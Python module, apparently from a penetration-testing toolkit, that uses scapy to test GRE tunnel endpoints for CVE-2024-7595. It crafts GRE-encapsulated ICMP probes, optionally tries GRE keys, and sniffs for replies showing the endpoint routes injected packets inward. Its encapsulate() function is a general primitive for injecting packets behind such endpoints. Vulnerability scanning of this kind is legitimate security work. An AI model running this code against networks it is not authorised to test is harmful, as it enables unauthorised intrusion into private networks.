"""GRE tunnel-injection reconnaissance.

GRE (RFC 2784) encapsulates an arbitrary inner packet in a thin GRE header
inside an outer IP packet (IP protocol 47). A tunnel endpoint that receives a
GRE packet decapsulates the inner packet and routes it onward. The weakness --
CVE-2024-7595 / CERT/CC VU#199397 (Vanhoef & Beitis) -- is that many endpoints
decapsulate **any** GRE packet addressed to them without checking that the outer
source IP is their configured tunnel peer. So a host with mere IP reachability to
such an endpoint can wrap an inner packet of its choosing in GRE, send it to the
endpoint, and have it injected into the network **behind** the endpoint.

GRE's optional key (RFC 2890) is a 32-bit cleartext selector, not authentication:
where an endpoint requires a key it is spoofable, and common/default keys are
worth trying. This module does not brute-force the full 32-bit space.

This is the GRE companion to the VXLAN work (Tung Hoang, "From Spoofing to
Tunneling", BH USA 2025 / DEF CON 33). ``scan()`` proves an endpoint
decapsulates unvalidated by sending a GRE-wrapped ICMP echo whose inner source
is our own (reachable) address and watching for the echo reply to come back
**un-encapsulated** -- the signature of decapsulate-and-route. Keep it to a
single authorised target.
"""

from scapy.all import (
    IP, GRE, ICMP, AsyncSniffer, conf, get_if_addr, L3RawSocket,
)

import ipaddress
import random
import time as _time

import sys
sys.path.append("..")

# IP protocol number for GRE.
GRE_PROTO = 47


def encapsulate(target_ip, inner_pkt, key=None, seqnum=None, ttl=64):
    """Wrap an inner IP packet in GRE addressed to ``target_ip``.

    ``inner_pkt`` is a scapy packet starting at the IP layer (the inner payload).
    If ``key`` is given the GRE key-present bit is set and the 32-bit key carried
    (RFC 2890); ``seqnum`` likewise sets the sequence-number field. Returns the
    full outer-IP/GRE/inner packet, ready to ``send()`` at L3.
    """
    gre = GRE()
    if key is not None:
        gre.key_present = 1
        gre.key = int(key)
    if seqnum is not None:
        gre.seqnum_present = 1
        gre.sequence_number = int(seqnum)
    return IP(dst=target_ip, ttl=ttl, proto=GRE_PROTO) / gre / inner_pkt


def build_icmp_probe(target_ip, inner_src, inner_dst, key=None, ident=None, seq=0):
    """Craft a GRE-encapsulated ICMP echo request for scanning ``target_ip``.

    The inner packet is ``IP(src=inner_src, dst=inner_dst)/ICMP(echo)``. Set
    ``inner_src`` to an address that routes back to you: if the endpoint
    decapsulates and routes the inner packet, ``inner_dst`` answers and the echo
    reply returns to ``inner_src`` as an ordinary (un-encapsulated) IP packet --
    the proof that the endpoint decapsulated unvalidated GRE.
    """
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    inner = IP(src=inner_src, dst=inner_dst) / ICMP(type=8, id=ident, seq=seq)
    pkt = encapsulate(target_ip, inner, key=key)
    return pkt, ident


def parse_echo_reply(packet, inner_src, inner_dst=None, ident=None):
    """Return reply intel if ``packet`` is an ICMP echo reply to our probe, else None.

    A decapsulated-and-routed probe comes back as a plain ICMP echo reply
    addressed to ``inner_src`` (our probe's inner source). We match on that, and
    optionally on the responder ``inner_dst`` and the ICMP ``ident`` so a probe's
    reply can't be confused with unrelated ICMP. Returns a dict with the
    responder IP and the ICMP id/seq.
    """
    if not packet.haslayer(IP) or not packet.haslayer(ICMP):
        return None
    ip = packet[IP]
    icmp = packet[ICMP]
    # ICMP type 0 == echo reply.
    if icmp.type != 0:
        return None
    if ip.dst != inner_src:
        return None
    if inner_dst is not None and ip.src != inner_dst:
        return None
    if ident is not None and getattr(icmp, 'id', None) != ident:
        return None
    return {'responder': ip.src, 'id': getattr(icmp, 'id', None),
            'seq': getattr(icmp, 'seq', None)}


def inner_probe_targets(overlay_cidr):
    """Pick inner ICMP target(s) for a suspected network behind the endpoint.

    Given the subnet you expect behind the endpoint, probe the two addresses most
    likely to answer: the first usable host (``.1``, the typical gateway/SVI) and
    the last usable host. Returns a list of target IP strings.
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    hosts = list(net.hosts())
    if not hosts:
        return [str(net.network_address)]
    targets = [str(hosts[0])]
    if len(hosts) > 1:
        targets.append(str(hosts[-1]))
    return targets


def _default_inner_src(iface, inner_src=None):
    """Our reachable source address for probe replies (iface IP unless overridden)."""
    if inner_src:
        return inner_src
    try:
        return get_if_addr(iface)
    except Exception:
        return conf.route.route('0.0.0.0')[1]


def _send(pkt, iface, count=1):
    """Send an outer-IP packet, letting the kernel route and resolve the next hop.

    scapy's default L3 socket resolves the destination MAC itself and silently
    falls back to a broadcast frame when it can't (e.g. ARP not yet cached),
    which many endpoints ignore. A kernel raw socket (L3RawSocket) hands the
    packet to the OS so routing and ARP/neighbour resolution happen normally --
    correct for both on-link and routed GRE endpoints.
    """
    sock = L3RawSocket(iface=iface)
    try:
        for _ in range(count):
            sock.send(pkt)
    finally:
        sock.close()


def scan(target_ip, inner_targets, iface, inner_src=None, keys=None,
         timeout=2.0, progress=None):
    """Test whether ``target_ip`` decapsulates unvalidated GRE and routes inward.

    For each inner target (and each candidate key, ``None`` meaning no key) send
    a GRE-wrapped ICMP echo and listen for the reply to return to ``inner_src``
    un-encapsulated. Returns a list of hit dicts:
    ``{inner_target, responder, key, id}``. An empty list means no decapsulation
    was observed (endpoint not vulnerable, filtered, or needs a key we didn't
    try).

    ``progress`` is an optional callable(inner_target, key, hit_or_None).
    """
    src = _default_inner_src(iface, inner_src)
    if keys is None:
        keys = [None]
    # Listen for echo replies addressed back to our inner source.
    bpf = 'icmp and dst host {}'.format(src)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(0.3)

    sent = []  # (inner_target, key, ident)
    for inner_dst in inner_targets:
        for key in keys:
            pkt, ident = build_icmp_probe(target_ip, src, inner_dst, key=key)
            _send(pkt, iface, count=2)
            sent.append((inner_dst, key, ident))

    _time.sleep(timeout)
    captured = sniffer.stop() or []

    hits = []
    seen = set()
    for inner_dst, key, ident in sent:
        hit = None
        for pkt in captured:
            info = parse_echo_reply(pkt, src, inner_dst=inner_dst, ident=ident)
            if info:
                dedup = (info['responder'], ident)
                if dedup in seen:
                    continue
                seen.add(dedup)
                hit = {'inner_target': inner_dst, 'responder': info['responder'],
                       'key': key, 'id': ident}
                hits.append(hit)
                break
        if progress:
            progress(inner_dst, key, hit)
    return hits
